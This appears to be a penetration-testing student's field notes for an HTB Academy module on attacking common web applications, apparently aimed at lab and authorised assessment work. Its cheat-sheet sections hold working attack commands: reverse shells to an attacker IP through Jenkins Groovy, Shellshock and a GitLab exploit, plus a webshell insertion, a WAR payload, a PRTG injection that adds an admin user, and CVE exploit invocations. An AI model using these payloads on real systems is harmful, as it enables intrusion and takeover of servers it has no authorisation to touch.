---
title: "Attacking Common Applications"
description: "CPTS field notes for HTB Academy module 24, Attacking Common Applications: condensed concepts, exact commands and a cheat sheet."
---

## Overview
A survey of the "off-the-shelf" applications a pentester runs into constantly on internal and external assessments: CMSs (WordPress, Joomla, Drupal), servlet containers/CI tools (Tomcat, Jenkins), monitoring tools (Splunk, PRTG), ticketing/collaboration platforms (osTicket, GitLab), plus a long tail of legacy/niche surfaces (ColdFusion, IIS tilde enumeration, LDAP injection, CGI/Shellshock, thick-client apps, mass assignment, binary-embedded credentials). The core lesson repeated throughout: these applications are rarely exploitable via a flashy zero-day: the overwhelming majority of real-world compromises come from **default/weak credentials** and **abusing built-in, documented functionality** (theme editors, script consoles, custom app uploads, notification scripts) rather than from CVEs. Thorough manual + automated enumeration consistently outperforms blind exploitation.

## Key Concepts

### Discovery & Enumeration Methodology
- Start broad: `nmap -p 80,443,8000,8080,8180,8888,10000 --open -oA web_discovery -iL scope_list` against the full scope, then feed the Nmap XML into **EyeWitness** (`eyewitness --web -x web_discovery.xml -d outdir`, Selenium screenshots + fingerprinting + suggested default creds) or **Aquatone** (`cat web_discovery.xml | ./aquatone -nmap`, clusters/categorizes pages, flags "High Value Targets" first). Iterate: broad port scan -> screenshot tool -> review -> deeper/full-port scan -> screenshot tool again.
- Keep a structured notebook (scope, scans, live hosts, application discovery, interesting hosts, exploitation per-host, post-exploitation per-host): set this up at the start of every engagement so report-writing and client Q&A later are painless.
- `/etc/hosts` entries are required for every Vhost-based lab target: `printf "%s\t%s\n\n" "$IP" "host1 host2 host3" | sudo tee -a /etc/hosts`.
- Never rely on scanners alone: the human element (manual browsing, curiosity about unfamiliar apps) consistently finds what automated tools miss.

### CMS Pattern (WordPress / Joomla / Drupal)
All three follow the same shape: fingerprint via `robots.txt`, page source (`curl | grep <AppName>`), README/CHANGELOG files, or a dedicated version-disclosure file (Joomla's `administrator/manifests/files/joomla.xml`, `plugins/system/cache/cache.xml`) -> enumerate plugins/themes/extensions via directory browsing or dedicated scanners (WPScan, droopescan, joomlascan) -> the overwhelming majority of CVEs live in third-party plugins/extensions, not core -> admin-panel access (via weak/default/brute-forced creds) almost always converts directly to RCE via a built-in code-editing feature (WordPress Theme Editor, Joomla Template Customise, Drupal PHP Filter module/backdoored module upload).
- WordPress: 5 user roles (Administrator > Editor > Author > Contributor > Subscriber); `wp-login.php` leaks username validity via different error messages for valid-vs-invalid usernames; XML-RPC (`/xmlrpc.php`) is the fast bruteforce vector for WPScan.
- Joomla: default admin login is `admin` with an install-time password (so only weak/guessable passwords are crackable, no universal default); login errors are generic (no user enumeration via message difference).
- Drupal: "Drupalgeddon" family (3 distinct core RCE CVEs) is the standout: CVE-2014-3704 (pre-auth SQLi -> create admin user), CVE-2018-7600/Drupalgeddon2 (pre-auth RCE via file upload), CVE-2018-7602/Drupalgeddon3 (authenticated RCE via Form API, needs valid session cookie).

### Tomcat
- Fingerprint via Server header, error pages, or the always-present `/docs` directory.
- Directory layout: `bin`/`conf`(`tomcat-users.xml` defines manager-gui/manager-script/manager-jmx/manager-status roles + creds)/`lib`/`webapps`(each app has `WEB-INF/web.xml` deployment descriptor mapping servlets to Java classes).
- `/manager/html` and `/host-manager` are the prime targets: weak/default creds (`tomcat:tomcat`, `admin:admin`) let you deploy a WAR file containing a JSP webshell for instant RCE. `msfvenom -p java/jsp_shell_reverse_tcp` generates one directly.
- Ghostcat (CVE-2020-1938): AJP protocol (port 8009) misconfiguration -> unauthenticated LFI limited to the webapps folder (can't read `/etc/passwd` but can read `WEB-INF/web.xml` and similar).
- Tomcat CGI (CVE-2019-0232, Windows only, `enableCmdLineArguments`): OS command injection via `&` as a batch command separator appended to a `.bat`/`.cmd` CGI script URL; patched via a character-blacklist regex that is bypassable with URL-encoding.

### Jenkins
- Runs on Tomcat, default port 8080; slave communication on port 5000. Frequently found with **no authentication at all**, or default/weak creds, and frequently running as root/SYSTEM.
- **Script Console** (`/script`) is the single most important feature to know: runs arbitrary Groovy, directly equivalent to a webshell: one-liners exist for both bash reverse shells (Linux) and `ProcessBuilder`/socket-based reverse shells (Windows).
- CVE-2018-1999002 + CVE-2019-1003000 chained = pre-auth RCE bypassing sandbox restrictions on vulnerable versions.

### Splunk & PRTG (Monitoring Tools)
- Splunk: trial license silently converts to the free, **no-authentication** tier after 60 days: a common forgotten/misconfigured instance. RCE is achieved by uploading a **custom application** containing a scripted input (`inputs.conf` referencing a `.py`/`.bat`/`.ps1` script in `bin/`) via "Install app from file"; the app auto-enables on upload, instantly firing the reverse shell, often landing as NT AUTHORITY\SYSTEM or root. On a Splunk **deployment server**, the same technique pushed into `$SPLUNK_HOME/etc/deployment-apps` propagates RCE to every connected Universal Forwarder.
- PRTG: default creds `prtgadmin:prtgadmin` are pre-filled on the login page and often left unchanged. CVE-2018-9276: authenticated command injection: the **Notification -> Execute Program -> Parameter field** is passed unsanitized into a PowerShell script; blind execution (no feedback) so success is verified externally (CrackMapExec, RDP, WinRM).

### osTicket & GitLab (Pivot/OSINT Value, Not Just Direct Exploits)
- osTicket: few core CVEs exist, so the real value is **abusing the ticket system to harvest a valid company email address**: submit a ticket, receive a `<ticketid>@company.com`-style temporary address, use that address to self-register on another exposed service (Slack, GitLab, etc.) requiring email verification. Support-agent ticket threads are also a goldmine for leaked cleartext credentials (e.g. agent resetting a VPN password and sending it in-portal) illustrating password-reuse risk; directly inspired by the HTB machine *Delivery*.
- GitLab: `/explore` surfaces public projects without any auth; open self-registration (`/users/sign_up`) often grants access to additional "internal" projects; the sign-up form itself leaks valid usernames/emails via "Email has already been taken" errors even when registration is disabled in settings. ExifTool image-metadata handling bug (GitLab CE ≤13.10.2) = authenticated RCE via a crafted image upload in a snippet.

### Thick Client Applications
- Two-tier (client talks directly to DB, insecure) vs three-tier (client -> app server -> DB, safer, but still vulnerable to the same classes of web bugs: SQLi, path traversal) architecture.
- Static analysis: decompile JAR (JD-GUI)/.NET assemblies (dnSpy, de4dot for deobfuscation)/EXE-DLL (CFF Explorer, Detect It Easy) to recover source, hardcoded secrets, and client-side validation logic that can be patched out or bypassed.
- Dynamic analysis: ProcMon to catch transient temp files (deny delete permission on the Temp folder first to "freeze" them for inspection), x64dbg memory-map dumping to extract embedded secondary executables/.NET payloads from a running process's memory.
- JAR files are directly editable zip archives: extract -> edit config (e.g. Spring `beans.xml` connection host/port) -> if the JAR is signed, strip the file hashes from `META-INF/MANIFEST.MF` and delete the `.RSA`/`.SF` signature files -> repackage with `jar -cmf MANIFEST.MF newfile.jar *` to bypass the integrity check.
- Client-enforced access control (e.g., a "ServerStatus" button greyed out for non-admins) is purely cosmetic if the server doesn't independently enforce it: decompiling and recompiling the GUI class with the restriction removed, or directly crafting the underlying protocol message, bypasses it entirely.
- Thick-client SQL injection is detectable the same way as web SQLi (error messages, logs) but exploited through the client's own request-building code rather than a browser; UNION-based injection can manufacture a fake "logged in as admin" record even when the legitimate password hash never matches, by controlling both the injected record and the plaintext password compared against it.

### ColdFusion
- Legacy Adobe Java-based web platform; CFML uses HTML-like tags (`<cfquery>`, `<cfloop>`, `<cfdirectory>`, `<cfexecute>`).
- Fingerprint via `.cfm`/`.cfc` extensions, `Server`/`X-Powered-By` headers, default port 8500, and `/CFIDE/administrator` (login page banner directly discloses the major version, e.g. "ColdFusion 8 Administrator").
- CVE-2010-2861: directory traversal via the `locale` parameter on several admin `.cfm` endpoints, classically used to read `[cf_root]/lib/password.properties` (stores encrypted credentials for DB/mail/LDAP connections).
- CVE-2009-2265: unauthenticated arbitrary file upload via the bundled FCKeditor package's `upload.cfm` connector -> drop a `.jsp` webshell for RCE, no auth required.

### IIS Tilde Enumeration
- Legacy IIS 8.3 short-filename generation (`SECRET~1` for `SecretDocuments`) is disclosed character-by-character via crafted `~<chars>` URL requests (200 vs 404 response narrows the short name). Automated via `IIS-ShortName-Scanner` (Java tool). Once a short name is found, the full filename is brute-forced with a wordlist filtered to matching prefixes (`egrep -r ^prefix wordlists | sed ...`) via gobuster with the relevant extensions.

### LDAP & LDAP Injection
- LDAP is a protocol (not itself a directory service) for querying/managing hierarchical directory data; Active Directory is Microsoft's directory service that uses LDAP as one of its access protocols (alongside Kerberos, DNS). No encryption by default: needs LDAPS/StartTLS.
- Injection works like SQLi but targets LDAP filter syntax: special chars `*`, `(`, `)`, `|`, `&`. Classic auth bypass: supplying `*` as username or password against a filter like `(&(objectClass=user)(sAMAccountName=$username)(userPassword=$password))` can make the query match any record, bypassing authentication entirely: confirmed via `ldapsearch` and tested directly against a login form once an LDAP service (port 389) is detected alongside a web app.

### Mass Assignment Vulnerabilities
- Frameworks (Ruby on Rails, and framework-agnostic patterns in Flask/Django) that bulk-bind all submitted form/JSON fields directly onto a model/object without an explicit whitelist let an attacker inject **extra, unintended parameters** (e.g. `admin=true`, or a Flask app's custom `confirmed` field) that the developer never meant to expose, silently escalating privilege or bypassing an approval workflow. Fix: explicit attribute whitelisting (Rails strong parameters / `params.require(...).permit(...)`), never trust-by-default on bulk-bound input.

### Credential Extraction from Binaries
- ELF binaries that embed DB connection logic: `gdb`+PEDA, set a breakpoint on the driver-connect call (e.g. `SQLDriverConnect`), run the program, and read the connection string (with embedded credentials) directly out of the register holding the argument at breakpoint-hit time.
- .NET DLLs: `Get-FileMetaData` to confirm .NET framework version, then open directly in **dnSpy** to read decompiled C#/VB source: connection strings and hardcoded passwords in controller classes are usually sitting in plain sight.

## Tools & Commands
### Discovery

```
sudo nmap -p 80,443,8000,8080,8180,8888,10000 --open -oA web_discovery -iL scope_list
eyewitness --web -x web_discovery.xml -d outdir
cat web_discovery.xml | ./aquatone -nmap
printf "%s\t%s\n\n" "$IP" "host1 host2" | sudo tee -a /etc/hosts
```

### WordPress

```
curl -s http://target | grep WordPress
sudo wpscan --url http://target --enumerate --api-token <token>
sudo wpscan --password-attack xmlrpc -t 20 -U john -P rockyou.txt --url http://target
# Theme Editor RCE (admin access required): add system($_GET['x']); to an inactive theme's 404.php
```

### Joomla

```
curl -s https://developer.joomla.org/stats/cms_version | python3 -m json.tool
curl -s http://target/administrator/manifests/files/joomla.xml | xmllint --format -
sudo pip3 install droopescan && droopescan scan joomla --url http://target
sudo python3 joomla-brute.py -u http://target -w http_default_pass.txt -usr admin
python2 joomla_dir_trav.py --url http://target/administrator/ --username admin --password admin --dir /  # CVE-2019-10945
```

### Drupal

```
curl -s http://target | grep Drupal
curl -s http://target/CHANGELOG.txt | grep -m2 ""
droopescan scan drupal -u http://target
python2.7 drupalgeddon.py -t http://target -u hacker -p pwnd          # CVE-2014-3704
python3 drupalgeddon2.py                                               # CVE-2018-7600
# msf: exploit/multi/http/drupal_drupageddon3                          # CVE-2018-7602, needs DRUPAL_SESSION cookie
```

### Tomcat

```
gobuster dir -u http://target:8180/ -w directory-list-2.3-small.txt
# msf: auxiliary/scanner/http/tomcat_mgr_login  (set STOP_ON_SUCCESS true)
msfvenom -p java/jsp_shell_reverse_tcp LHOST=IP LPORT=PORT -f war > backup.war
zip -r backup.war cmd.jsp                                              # manual JSP webshell WAR
nmap -sV -p 8009,8080 target                                           # AJP/Ghostcat check
python2.7 tomcat-ajp.lfi.py target -p 8009 -f WEB-INF/web.xml          # CVE-2020-1938
ffuf -w common.txt -u http://target:8080/cgi/FUZZ.bat                  # CVE-2019-0232 CGI discovery
http://target:8080/cgi/welcome.bat?&dir                                # command injection via & separator
```

### Jenkins

```
http://target:8000/script                                              # Script Console
# Groovy bash reverse shell:
r = Runtime.getRuntime(); p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/IP/PORT;cat <&5 | while read line; do $line 2>&5 >&5; done"] as String[]); p.waitFor()
```

### Splunk

```
sudo nmap -sV target                                                   # ports 8000/8089
tar -cvzf updater.tar.gz splunk_shell/                                  # custom scripted-input app
# upload via Settings > Apps > Install app from file -> auto-enables -> reverse shell fires
```

### PRTG

```
curl -s http://target:8080/index.htm -A "Mozilla/5.0..." | grep version
# Setup > Account Settings > Notifications > Add new > EXECUTE PROGRAM > outfile.ps1
# Parameter: test.txt;net user x Pwn3d! /add;net localgroup administrators x /add    (CVE-2018-9276)
sudo crackmapexec smb target -u newuser -p NewPass!                    # verify local admin
```

### osTicket / GitLab

```
sudo python3 dehashed.py -q company.local -p                           # cleartext cred OSINT
./gitlab_userenum.sh --url http://target:8081/ --userlist users.txt
python3 gitlab_13_10_2_rce.py -t http://target:8081 -u user -p pass -c 'bash -i >&/dev/tcp/IP/PORT 0>&1'
```

### ColdFusion

```
searchsploit adobe coldfusion
python2 14641.py target 8500 "../../../../../../ColdFusion8/lib/password.properties"   # CVE-2010-2861
python3 50057.py                                                       # CVE-2009-2265 FCKeditor upload RCE
```

### IIS Tilde

```
java -jar iis_shortname_scanner.jar 0 5 http://target/
egrep -r ^prefix /usr/share/wordlists/* | sed 's/^[^:]*://' > /tmp/list.txt
gobuster dir -u http://target/ -w /tmp/list.txt -x .aspx,.asp
```

### LDAP

```
ldapsearch -H ldap://host:389 -D "cn=admin,dc=example,dc=com" -w secret -b "ou=people,dc=example,dc=com" "(mail=x@y.com)"
# auth bypass test: username=* password=anything (or vice versa)
```

### Binary credential extraction

```
gdb ./binary -> set disassembly-flavor intel -> disas main -> b *<addr of SQLDriverConnect call> -> run
Get-FileMetaData .\Something.dll                                       # confirm .NET, then open in dnSpy
```

### CGI / Shellshock

```
gobuster dir -u http://target/cgi-bin/ -w small.txt -x cgi
curl -H 'User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/IP/PORT 0>&1' http://target/cgi-bin/access.cgi
```

## Enumeration
- Always layer manual (curl/grep, page-source review, robots.txt/README/CHANGELOG) with automated (WPScan, droopescan, joomlascan, IIS-ShortName-Scanner, EyeWitness/Aquatone) enumeration: each catches things the other misses.
- Build an "interesting hosts" list early and don't jump straight to exploitation: thorough enumeration first avoids tunnel-visioning on the first possible flaw found.
- For CMS targets, always separately enumerate core version, theme(s), and every plugin/extension: the vast majority of exploitable CVEs live in plugins, not core.

## Exploitation / Technique Walkthrough
1. Identify the application via fingerprinting (headers, default files, page source, dedicated version-disclosure endpoints).
2. Check for weak/default/no authentication first: this alone resolves most real-world engagements for these application classes.
3. If authenticated access is gained, look for a built-in "write code and run it" feature (theme/template editor, script console, custom app/notification upload): this is almost always faster and more reliable than a version-specific CVE.
4. Only fall back to a known-CVE exploit (searchsploit, public PoC scripts, Metasploit modules) when built-in functionality abuse isn't available or the version is confirmed vulnerable.
5. For thick clients and binaries, combine static decompilation (recover logic/secrets) with dynamic analysis (memory dumps, breakpoints) and traffic capture (Wireshark) to fully understand and then bypass client-side controls.

## Privilege Escalation Notes
- Tomcat, Jenkins, Splunk, and PRTG are all very frequently found running as root (Linux) or SYSTEM (Windows): successful RCE against any of them is often an instant privileged foothold, not just a low-priv shell.
- vCenter on Windows (mentioned in Other Notable Applications) is a strong candidate for JuicyPotato-style follow-up privilege escalation if a lower-priv shell is obtained first.

## Cheat Sheet / Quick Reference
- EyeWitness/Aquatone first on any new scope: they triage hundreds of hosts into a short "worth digging into" list.
- Tomcat `/manager/html`, Jenkins `/script`, and Splunk's "Install app from file" are the three single most valuable "built-in RCE" features to remember in this module.
- Drupalgeddon(1/2/3), Ghostcat, Ghostcat's CGI cousin (CVE-2019-0232), Shellshock, and the two ColdFusion CVEs are the handful of named CVEs worth memorizing by name and effect.
- GitLab and osTicket are valuable even fully unauthenticated: for OSINT/email-harvesting/username-enumeration, not just direct RCE.
- A client-side "greyed out" button or disabled feature in a thick client is never a real security control: verify server-side enforcement independently.

## Related HTB Machines / Labs
- *Delivery* (osTicket email-harvesting-to-signup chain), *Netmon* (PRTG), *Haystack* (Elasticsearch), *Zipper* (Zabbix API RCE): all explicitly referenced in-module as real-world illustrations of these techniques.
- Module's own 3 Skills Assessments: (I) enumerate a hardened network for one vulnerable application and obtain a foothold; (II) deep iterative enumeration of a deceptively uninteresting host plus a hinted GitLab vhost; (III) Windows host, Administrator creds already known, recover a hardcoded MSSQL password from a binary/DLL (ties directly to the GDB/dnSpy credential-extraction technique).

## Gotchas & Lessons Learned
- A forgotten/expired trial license (Splunk) silently downgrading to a no-auth free tier is a realistic and recurring finding: always test instances that look "too old to matter."
- Tomcat's AJP-based Ghostcat LFI is confined to the webapps folder: don't expect `/etc/passwd` access; test for `WEB-INF/web.xml` instead.
- GitLab's sign-up-based username/email enumeration still works even when "Sign-up enabled" is unchecked in settings: the `/users/sign_up` page itself remains reachable.
- A JAR's digital signature is not a real barrier once you have local file access: stripping `MANIFEST.MF` hashes and the `.RSA`/`.SF` files is trivial and fully disables the integrity check.
- In WAR-shell cleanup, remember Tomcat's "Undeploy" only removes the webapps/app directory artifacts: always still list the activity/artifacts in the report appendix regardless of whether cleanup succeeded.
- Shellshock, Ghostcat, and the Drupalgeddon trio are all a decade or less old (not ancient): don't assume "the target looks old" means "not worth testing," since legacy software persists far longer than patch cycles suggest.
